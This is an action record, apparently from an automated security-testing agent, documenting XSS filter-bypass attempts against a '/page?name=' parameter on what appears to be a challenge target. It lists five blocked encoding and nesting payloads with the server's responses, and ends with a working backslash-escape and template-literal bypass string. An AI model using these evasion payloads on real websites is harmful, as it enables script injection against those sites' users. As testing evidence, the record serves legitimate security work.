# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 编码与拆分绕过类Payload测试结果\n\n对 `/page?name=` 完成5个编码/拆分类payload测试，全部被拦截：\n\n| # | Payload | 被拦截字符 | 响应 |\n|---|---------|-----------|------|\n| 1 | `\u0026#60;script\u0026#62;alert(\u0026#39;XSS\u0026#39;)\u0026#60;/script\u0026#62;` | `S` (uppercase from XSS) | \"Sorry you can't use: 'S'\" |\n| 2 | `\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/scr\u003c/script\u003eipt\u003e` | `\u003c` | \"Sorry you can't use: '\u003c'\" |\n| 3 | `\u003cscript\u003edocument.write('XSS')\u003c/script\u003e` | `\u003c` | \"Sorry you can't use: '\u003c'\" |\n| 4 | `javascript:alert('XSS')` | `'` | \"Sorry you can't use: '''\" |\n| 5 | `\u003ca href=\"javascript:alert('XSS')\"\u003eclick\u003c/a\u003e` | `\u003c` | \"Sorry you can't use: '\u003c'\" |\n\n所有请求返回HTTP 200，响应体817字节（错误页，script标签被移除）。\n\n### 结论\n- HTML实体编码绕过失败：过滤检查的是URL解码后的原始字符，`\u0026#60;` 不会被还原为 `\u003c` 再检查，但payload中仍含大写字母(XSS)和单引号。\n- 嵌套拆分绕过失败：`\u003c` 在输入最前端即被检测。\n- 伪协议/标签注入路线不可用：注入上下文为script字符串（`var name=\"[INPUT]\"`），非HTML属性/标签上下文，即使绕过过滤也无法触发标签解析。\n- 成功路线仍为反斜杠逃逸+模板字符串：`%5C%22%3Balert%28%60%5Cx58%5Cx53%5Cx53%60%29%2F%2F`。","identifier":"evidence_encoding_split_payloads","next_movements":[{"content":"编码与拆分绕过类Payload测试已完成，5个payload全部被拦截","id":"encoding_split_payload_test","op":"done"}]}
```

